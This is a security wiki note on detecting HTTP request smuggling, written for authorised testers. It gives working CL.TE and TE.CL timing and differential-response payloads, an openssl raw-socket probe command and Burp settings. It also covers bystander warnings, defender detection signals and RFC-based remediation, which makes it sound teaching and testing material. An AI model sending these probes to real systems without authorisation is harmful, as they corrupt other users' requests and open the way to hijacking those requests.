# Detecting Request Smuggling

Finding a desync is a three-stage escalation — a harmless baseline, a timing probe that stalls only the back-end, then a differential-response test that proves the smuggled prefix really lands — and each stage is more dangerous to bystanders than the last.

> [!warning] Authorised use only, and this one hurts bystanders
> A smuggling probe does not stay on your connection. The whole mechanism is that leftover bytes are glued onto **the next request that arrives on the shared back-end connection**, and you do not get to choose whose request that is. A timing probe can stall a pooled connection, wedge a connection pool, log real users out, or hand one customer's response to another. Test only systems you own or hold **explicit written authorisation** to test, with request smuggling named in scope and a coordinated window agreed. PortSwigger's own guidance is explicit: if your attack interferes with a request that was not your own detection request, "this means that another application user was affected by your attack" and "you should exercise caution" before continuing.

---

## Overview

You are hunting for a **parser differential**: a case where the front-end and the back-end compute different lengths for the same request body. You cannot see either parser, so you infer the disagreement from its side effects, in this order:

| Stage | Question answered | Bystander risk | Evidence strength |
| --- | --- | --- | --- |
| 0. Baseline | What does a clean request look like? | None | Required for everything else |
| 1. Timing probe | Does one hop wait for bytes the other never sends? | Low — stalls the connection, corrupts nothing | Suggestive |
| 2. Differential response | Does my prefix actually land on the next request? | **High — the "next request" may be a real user's** | Conclusive |
| 3. Impact proof | What can the prefix do? | High | Report-grade |

Never skip stage 0, and never jump straight to stage 2. Timing costs no victim; differential testing does.

---

## Stage 0 — establish a baseline

Record, for the endpoint you intend to probe, the status code, response length and **time to first byte** of an ordinary request. A desync is recognised as a deviation, and you cannot recognise a deviation from an endpoint you have never measured.

```bash
# Baseline: 10 identical requests, report per-request total time
for i in $(seq 1 10); do
  curl -s -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' \
    -X POST --data 'x=1' https://target.example/search
done
```

Pick a **POST endpoint that responds quickly and predictably**. Slow search endpoints and anything that hits a third-party API produce timing noise that will generate false positives all afternoon.

---

## Stage 1 — timing-based detection

The idea is to send a request that both hops accept, but which leaves **the back-end** waiting for bytes that the front-end has already decided not to send. The back-end blocks until its read timeout expires, and that timeout is visible to you as a multi-second response.

### CL.TE timing probe

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 4
Transfer-Encoding: chunked

1
A
X
```

The body on the wire is `1\r\nA\r\nX` — seven bytes. The front-end trusts `Content-Length: 4` and forwards only the first four (`1\r\nA`), dropping the trailing `X`. The back-end trusts `Transfer-Encoding`, reads a one-byte chunk containing `A`, and then blocks waiting for the terminating `0\r\n\r\n` chunk that will never arrive. **A multi-second delay means the back-end is chunked-parsing a body the front-end length-framed: CL.TE.**

If the target is TE.CL instead, the front-end drops the request as an invalid chunked stream, or the back-end reads exactly four bytes and returns immediately. Either way — no delay.

### TE.CL timing probe

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 6
Transfer-Encoding: chunked

0

X
```

The body is `0\r\n\r\nX` — six bytes. The front-end trusts `Transfer-Encoding`, sees the terminating `0` chunk, and forwards only the five bytes up to and including it, dropping `X`. The back-end trusts `Content-Length: 6`, has received five, and blocks waiting for the sixth. **A multi-second delay here means TE.CL.**

> [!caution] The TE.CL probe is the more dangerous of the two
> If the target turns out to be **CL.TE** rather than TE.CL, the back-end reads the `0` chunk, finishes the request, and leaves `X` in its buffer as a prefix on the next request on that connection. That next request may belong to a real user, who will receive an error. Send the CL.TE probe first; only send the TE.CL probe once you have ruled CL.TE out.

### Reading the result

| Observation | Interpretation |
| --- | --- |
| Delay ≈ back-end read timeout (typically 5–30 s), reproducible | Strong desync candidate |
| Delay on one probe only, other returns instantly | Clean signal — that probe names the variant |
| Both probes delay | Suspect a generic slow endpoint or an intermediate stalling on malformed input; re-baseline elsewhere |
| Neither delays | No desync *with this obfuscation*. Retry with the [[TE.TE-Request-Smuggling]] header-obfuscation forms before concluding the target is safe |
| Immediate `400`/`403`/`501` | A hop is correctly rejecting ambiguous framing — usually good news for the defender, and worth reporting as the control that works |

A raw-socket version, when your proxy insists on repairing the headers:

```bash
# CL.TE timing probe over TLS with byte-exact control.
# printf expands \r and \n in its format string to real CR LF bytes (verified with xxd: 0d 0a).
# Use printf, never echo -- echo emits the backslashes literally and the server sees garbage.
time printf 'POST / HTTP/1.1\r\nHost: target.example\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nA\r\nX' \
  | openssl s_client -quiet -connect target.example:443 -servername target.example
```

`openssl s_client` is used here because `curl` normalises `Transfer-Encoding` and recomputes `Content-Length` — it cannot send a deliberately conflicting pair. Both binaries were verified present on the authoring host: `/usr/bin/openssl` (OpenSSL 3.6.3) and `/usr/bin/curl` (curl 8.20.0). `ncat` and `socat` are equally usable substitutes for plaintext targets.

---

## Stage 2 — differential responses

Timing is suggestive, not conclusive: slow endpoints, rate limiters and TLS renegotiation all produce delays. Confirmation requires proving that your prefix **landed on a subsequent request**. You do this by smuggling a prefix that makes the *next* request on the connection produce an obviously different response — the canonical choice being a request line for a path that 404s.

Send the attack request, then immediately send an ordinary request to the same host. If the second response is a `404` for a path you did not request, the prefix landed.

### CL.TE confirmation

```http
POST /search HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 49
Transfer-Encoding: chunked

e
q=smuggling&x=
0

GET /404 HTTP/1.1
Foo: x
```

The body is exactly 49 bytes: `e\r\n` (3) + `q=smuggling&x=\r\n` (16) + `0\r\n` (3) + `\r\n` (2) + `GET /404 HTTP/1.1\r\n` (19) + `Foo: x` (6). The front-end forwards all 49; the back-end chunk-parses, consumes the 14-byte (`0xe`) chunk, hits the `0` terminator and stops — leaving `GET /404 HTTP/1.1\r\nFoo: x` as a prefix. The next request on that connection is concatenated onto `Foo: x`, so the back-end services `GET /404` and returns a `404`.

Verify any byte count you write yourself rather than trusting the diagram:

```bash
python3 -c 'b="e\r\nq=smuggling&x=\r\n0\r\n\r\nGET /404 HTTP/1.1\r\nFoo: x"; print(len(b))'
# 49
```

### TE.CL confirmation

```http
POST /search HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

7b
GET /404 HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 144

x=
0

```

The front-end chunk-parses and forwards everything. The back-end trusts `Content-Length: 4`, reads only `7b\r\n`, and treats the rest as the start of the next request — servicing `GET /404`.

`7b` is hex for 123, the exact length of the smuggled block from `GET` through `x=`. **This value changes the moment you change the host name**, so recompute it:

```bash
python3 - <<'PY'
smuggled = ("GET /404 HTTP/1.1\r\n"
            "Host: vulnerable-website.com\r\n"
            "Content-Type: application/x-www-form-urlencoded\r\n"
            "Content-Length: 144\r\n"
            "\r\n"
            "x=")
print(len(smuggled), format(len(smuggled), 'x'))   # 123 7b
PY
```

The trailing `Content-Length: 144` on the smuggled request makes the back-end wait for a 144-byte body, which the *next* user's request supplies — that is the pivot into [[Exploiting-Request-Smuggling|capturing other users' requests]], so keep it small during detection.

### Rules that make stage 2 valid

- **Send the attack request and the normal request over different network connections.** They must both be routed into the shared back-end pool; sending them down one client connection tests something else entirely.
- **Expect to repeat.** You are racing legitimate traffic for the poisoned connection. A single failure proves nothing; three consecutive clean 404s is a result.
- **A load balancer can defeat you.** If the two requests are routed to different back-ends the attack cannot land. Pin to one edge node if the architecture lets you.
- **If the 404 shows up somewhere other than your own follow-up request, you hit a real user.** Stop, record the time, and raise it with the client before continuing.
- **Use an inert marker path you control.** `GET /404` is fine; a live exploit path is not.

---

## Stage 3 — Burp Repeater workflow

Burp will silently repair your payload unless you stop it. Configure this before your first send:

```text
1. Repeater tab > Repeater menu  >  uncheck "Update Content-Length"
   (Without this, Burp recomputes Content-Length and your CL/TE conflict disappears.)

2. Inspector panel  >  disable automatic header fix-ups for the request.

3. Request view  >  "\n" (Show non-printable characters) toggle ON
   so you can see exactly where \r\n sits. Line endings are the payload.

4. Right-click the request  >  "Change request method"/protocol as needed;
   for HTTP/1 framing tests force HTTP/1.1 rather than letting Burp negotiate h2.

5. Select both tabs  >  right-click  >  "Add tabs to group"
   Then set the group's send mode to  "Send group in sequence (single connection)".
   This is what pipelines the attack and follow-up onto ONE connection.
   Use "Send group in sequence (separate connections)" for stage-2 differential
   testing, where the two requests must travel independently.

6. For HTTP/2 downgrade testing, enable
   "Allow HTTP/2 ALPN override" and use the raw HTTP/2 message editor
   so Burp does not reject CR/LF in header values.
```

The two send modes are not interchangeable and choosing the wrong one is the most common reason a real vulnerability appears not to reproduce. Single-connection sequence proves the *framing* discrepancy; separate-connections sequence proves the *pooled back-end* discrepancy, which is the one with real-world impact.

For HTTP/2-specific probing (H2.CL, H2.TE, CRLF in field values) see [[HTTP-2-Desync-Attacks]]; for automation see [[Request-Smuggling-Tooling]].

---

## Impact

Detection itself carries impact, which is why it belongs in the risk section rather than being treated as a passive activity.

| Detection action | Effect on the target | Blast radius |
| --- | --- | --- |
| Baseline requests | None | None |
| CL.TE timing probe | One back-end worker blocked until read timeout | The pooled connection; degraded throughput |
| TE.CL timing probe | As above, **plus** a stray `X` prefix if the target is actually CL.TE | One arbitrary user gets an error |
| Differential 404 probe | A real request is rewritten to `/404` | One arbitrary user per successful probe |
| Repeated probing | Connection pool churn, worker exhaustion | Site-wide degradation or outage |
| Successful confirmation | Proves an unauthenticated attacker can rewrite arbitrary users' requests | Whole application; see [[Exploiting-Request-Smuggling]] |

---

## Detection (defender side)

The same signals that let you find a desync let a defender find someone probing for one.

- **Conflicting framing headers.** Any request carrying both `Content-Length` and `Transfer-Encoding`, duplicate `Content-Length` values, or `Transfer-Encoding: chunked, chunked` is a probe. There is no legitimate client that emits these.
- **Obfuscated `Transfer-Encoding`.** Alert on the header name with leading/trailing whitespace, a tab before the value, unusual casing, or a value other than `chunked`/`identity` — the [[TE.TE-Request-Smuggling]] forms.
- **Malformed chunk framing.** Non-hex chunk-size lines, bodies that end mid-chunk, chunk sizes that disagree with the declared `Content-Length`.
- **Per-connection request-count mismatch.** Instrument the front-end and back-end to log a request counter per upstream connection and alarm when the back-end processes more logical requests than the front-end forwarded. This is the single highest-fidelity smuggling signal available and it catches variants no signature knows about.
- **Latency outliers on fast endpoints.** Track median TTFB per route; a POST endpoint whose p50 is 40 ms suddenly producing 5–30 s responses from one source is a timing probe. Correlate with the framing-header alerts above.
- **`404`s that do not match the client's requested path** in the front-end log — the fingerprint of a landed differential probe.
- **Response/request correlation drift.** Responses whose `Set-Cookie` or session context does not match the requesting client indicate the desync has already progressed past detection into [[Exploiting-Request-Smuggling|response queue poisoning]].

Feed these to the WAF as *reject* rules, not *alert* rules: an ambiguous request has no valid interpretation, so there is nothing to lose by dropping it.

---

## Remediation

Detection is not a control. The fix is to remove the ambiguity so there is nothing to detect.

- **Reject ambiguous requests at the first hop.** RFC 9112 §6.1 requires a server that receives both `Transfer-Encoding` and `Content-Length` to treat the message as unrecoverable; §6.3 requires rejecting duplicate or conflicting `Content-Length` values. Answer `400 Bad Request` and **close the connection** — leaving it open with an unparsed remainder is itself a desync.
- **Normalise before forwarding.** The front-end should re-serialise every request into one canonical form (a single, accurate `Content-Length`, chunking resolved) so the back-end cannot reach a different conclusion.
- **Run the same parser on both hops** where possible. Most real smuggling bugs are vendor mismatches — nginx in front of a bespoke app server, a CDN in front of Netty — not a single server being individually wrong.
- **Strip framing and hop-by-hop headers at trust boundaries.** Client-supplied `Transfer-Encoding`, `Content-Length`, `Connection` and `Upgrade` must never survive a hop unexamined.
- **Cap the damage from a desync that does happen.** Reduce back-end keep-alive reuse, set aggressive read timeouts on the back-end so a stalled worker recycles quickly, and close the upstream connection on any parse error rather than attempting recovery.
- **Prefer HTTP/2 end to end**, which eliminates the framing ambiguity structurally — see [[HTTP-2-Desync-Attacks]] for why the downgrade, not HTTP/2, is the hazard.

---

## References

- PortSwigger Web Security Academy — [Finding HTTP request smuggling vulnerabilities](https://portswigger.net/web-security/request-smuggling/finding)
- PortSwigger Web Security Academy — [HTTP request smuggling](https://portswigger.net/web-security/request-smuggling)
- PortSwigger Research — James Kettle, [HTTP Desync Attacks: Request Smuggling Reborn](https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn) (2019) — origin of the timing-based detection methodology
- RFC 9112 — HTTP/1.1 (§6.1 `Transfer-Encoding`, §6.2 `Content-Length`, §6.3 message body length precedence)
- CWE-444 — [Inconsistent Interpretation of HTTP Requests](https://cwe.mitre.org/data/definitions/444.html)
- OWASP WSTG — WSTG-INPV-15, Testing for HTTP Splitting/Smuggling

## Related

- [[HTTP-Request-Smuggling]] — the hub note explaining the framing root cause these probes are testing for.
- [[CL.TE-Request-Smuggling]] — the variant identified by a delay on the first timing probe.
- [[TE.CL-Request-Smuggling]] — the variant identified by a delay on the second timing probe.
- [[TE.TE-Request-Smuggling]] — obfuscation forms to try before concluding a target is not vulnerable.
- [[HTTP-2-Desync-Attacks]] — probing the h2-to-h1 downgrade, where the framing ambiguity is re-introduced.
- [[Exploiting-Request-Smuggling]] — what to do once a differential probe has confirmed the desync.
- [[Request-Smuggling-Tooling]] — Burp HTTP Request Smuggler and `smuggler.py`, which automate these probes.
- [[Browser-Powered-Desync]] — client-side desync detection, which needs no front-end/back-end discrepancy.
- [[Burp-Suite]] — the proxy whose automatic header repair must be disabled before any of this works.
